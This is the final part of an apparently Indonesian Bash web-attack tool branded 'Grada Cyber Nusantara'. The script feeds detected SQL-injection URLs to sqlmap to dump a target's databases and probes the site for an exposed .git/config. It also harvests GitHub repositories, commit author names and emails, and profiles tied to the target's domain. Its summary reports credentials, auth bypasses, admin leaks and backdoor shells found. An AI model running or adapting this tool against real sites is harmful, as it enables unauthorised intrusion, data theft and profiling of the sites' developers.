print(f"  {C['C']}VALIDATION LOG  : ./{OUTDIR}/validation_detail.txt{C['X']}")
print(f"  {C['Y']}STATUS          : 80% DEVELOPMENT{C['X']}")
PYEOF
    cp -f "$REPORT" "$OUTDIR/grada_cyber.txt" 2>/dev/null || true
}

run_external_tools() {
    log "TOOLS" "menjalankan tools eksternal (sequential)..." "$C"
    if command -v sqlmap >/dev/null 2>&1 && [ -s "$OUTDIR/exploit_log.txt" ]; then
        local url_sqli
        url_sqli=$(grep "SQLI VERIFIED" "$OUTDIR/exploit_log.txt" 2>/dev/null | head -1 | awk '{print $2}')
        if [ -n "$url_sqli" ]; then
            log "SQLMAP" "dump via sqlmap..." "$Y"
            sqlmap -u "$url_sqli" --batch --level=2 --risk=1 --threads=1 --delay=1 --dbs --output-dir="$OUTDIR/sqlmap" 2>/dev/null >> "$OUTDIR/database_dump.txt"
            log "SQLMAP" "selesai" "$G"
        fi
    fi
    if command -v whatweb >/dev/null 2>&1; then
        whatweb -a 2 "$TARGET" > "$OUTDIR/whatweb.txt" 2>/dev/null
        log "WHATWEB" "selesai" "$G"
    fi
    log "TOOLS" "ffuf/nikto di-skip (agresif) - pakai sequential mode" "$D"
}

run_github() {
    log "GITHUB" "developer discovery..." "$C"
    local domain short out dev_out
    domain=$(echo "$TARGET" | sed -E 's#^https?://##; s#/.*$##')
    short=$(echo "$domain" | sed -E 's/\.[a-z]+$//')
    out="$OUTDIR/github.txt"
    dev_out="$OUTDIR/developer_found.txt"

    log "GIT" ".git/config leak..." "$Y"
    local gitcfg
    gitcfg=$(curl -s --connect-timeout 6 "$TARGET/.git/config" 2>/dev/null)
    if echo "$gitcfg" | grep -qi "repositoryformatversion"; then
        echo "$gitcfg" | grep -E "url =|email|name" >> "$dev_out"
        echo "$gitcfg" | grep -oE 'github\.com[:/][^/ ]+' | sed -E 's#.*github\.com[:/]##' | awk -F'/' '{print $1}' | sort -u | while read -r u; do
            [ -n "$u" ] && echo "[GIT] github user: $u" >> "$dev_out"
        done
    fi

    log "API" "search github..." "$Y"
    for q in "$domain" "${short}"; do
        local resp
        resp=$(curl -s -H "Accept: application/vnd.github+json" \
            "https://api.github.com/search/repositories?q=${q}&per_page=10" 2>/dev/null)
        echo "$resp" | python3 -c '
import sys, json
try: d=json.load(sys.stdin)
except: sys.exit(0)
for it in d.get("items",[]):
    owner=(it.get("owner") or {}).get("login","")
    print(f"[REPO] {owner}/{it.get(\"name\",\"\")}  {it.get(\"html_url\",\"\")}")
' >> "$out" 2>/dev/null

        resp=$(curl -s -H "Accept: application/vnd.github+json" \
            "https://api.github.com/search/commits?q=${q}&per_page=10" 2>/dev/null)
        echo "$resp" | python3 -c '
import sys, json
try: d=json.load(sys.stdin)
except: sys.exit(0)
for it in d.get("items",[])[:10]:
    c=it.get("commit",{}); au=c.get("author",{})
    print(f"[COMMIT] {au.get(\"name\",\"\")} <{au.get(\"email\",\"\")}>  {it.get(\"html_url\",\"\")}")
' >> "$out" 2>/dev/null
    done

    log "PROFILE" "enrich user..." "$Y"
    if [ -s "$dev_out" ]; then
        grep -oE 'github\.com/[A-Za-z0-9_.-]+' "$dev_out" 2>/dev/null | \
        sed 's#github\.com/##' | sort -u | head -5 | while read -r u; do
            [ -z "$u" ] && continue
            curl -s -H "Accept: application/vnd.github+json" \
                "https://api.github.com/users/${u}" 2>/dev/null | python3 -c '
import sys, json
try: d=json.load(sys.stdin)
except: sys.exit(0)
print(f"[PROFILE] {d.get(\"login\",\"\")} name={d.get(\"name\",\"\")} bio={d.get(\"bio\",\"\")}")
' >> "$dev_out" 2>/dev/null
        done
    fi

    {
        echo ""
        echo "=== GITHUB DEVELOPER DISCOVERY ==="
        cat "$out" 2>/dev/null
        echo ""
        echo "=== DEVELOPER FOUND ==="
        cat "$dev_out" 2>/dev/null
    } >> "$REPORT"

    echo -e "${G}  [+] github    -> ./${OUTDIR}/github.txt${X}"
    echo -e "${G}  [+] developer -> ./${OUTDIR}/developer_found.txt${X}"
    echo ""
}

has_content() {
    local f="$OUTDIR/$1"
    [ -s "$f" ] && [ "$(grep -cv '^[[:space:]]*$' "$f" 2>/dev/null || echo 0)" -gt 0 ]
}

summary() {
    local d="$OUTDIR"
    echo -e "${M}  ============================================================${X}"
    echo -e "${M}   GRADA CYBER NUSANTARA  |  target: ${TARGET}${X}"
    echo -e "${M}  ============================================================${X}"
    has_content "verified_data.txt"  && echo -e "  ${G}verified_data.txt${X}  : hasil verifikasi final (multi-stage)"
    has_content "database_dump.txt" && echo -e "  ${G}database_dump.txt${X} : auto dump database (verified)"
    has_content "admin_leaks.txt"   && echo -e "  ${G}admin_leaks.txt${X}   : admin dashboard bocor (verified)"
    has_content "creds_found.txt"   && echo -e "  ${G}creds_found.txt${X}   : credential verified"
    has_content "auth_bypass.txt"   && echo -e "  ${G}auth_bypass.txt${X}   : login bypass verified"
    has_content "backdoor_shell.txt"&& echo -e "  ${G}backdoor_shell.txt${X}: backdoor & shell verified"
    has_content "bug_report.txt"    && echo -e "  ${G}bug_report.txt${X}    : bug & celah"
    has_content "api_endpoints.txt" && echo -e "  ${G}api_endpoints.txt${X} : endpoint API verified"
    has_content "exploit_log.txt"   && echo -e "  ${G}exploit_log.txt${X}   : xss/sqli/creds hit"
    has_content "validation_detail.txt" && echo -e "  ${C}validation_detail.txt${X}: bukti multi-stage verifikasi"
    has_content "unverified.txt"    && echo -e "  ${Y}unverified.txt${X}    : temuan gagal validasi"
    has_content "github.txt"        && echo -e "  ${G}github.txt${X}        : developer / repo"
    has_content "developer_found.txt" && echo -e "  ${G}developer_found.txt${X}: developer discovery"
    echo ""
    if [ -s "$REPORT" ]; then
        echo -e "  ${G}${REPORT}${X} : LAPORAN LENGKAP SEMUA HASIL"
        echo -e "  ${D}  -> ./${REPORT}${X}"
        echo -e "  ${D}  -> ./${OUTDIR}/grada_cyber.txt${X}"
    fi
    echo ""
    echo -e "${Y}  STATUS: 85% DEVELOPMENT - hasil belum valid ada di unverified.txt${X}"
    echo -e "${D}  developer : ${AUTHOR}${X}"
    echo -e "${D}  org       : ${ORG}${X}"
    echo ""
}

clear 2>/dev/null || true
banner
check_deps
ask_target

log "INIT" "author=$AUTHOR  org=$ORG" "$C"
log "INIT" "target=$TARGET  budget=$MAX_PAGES  mode=sequential  delay=${DELAY}s" "$C"
echo ""
run_engine
echo ""
run_external_tools
echo ""
run_github
echo ""
summary
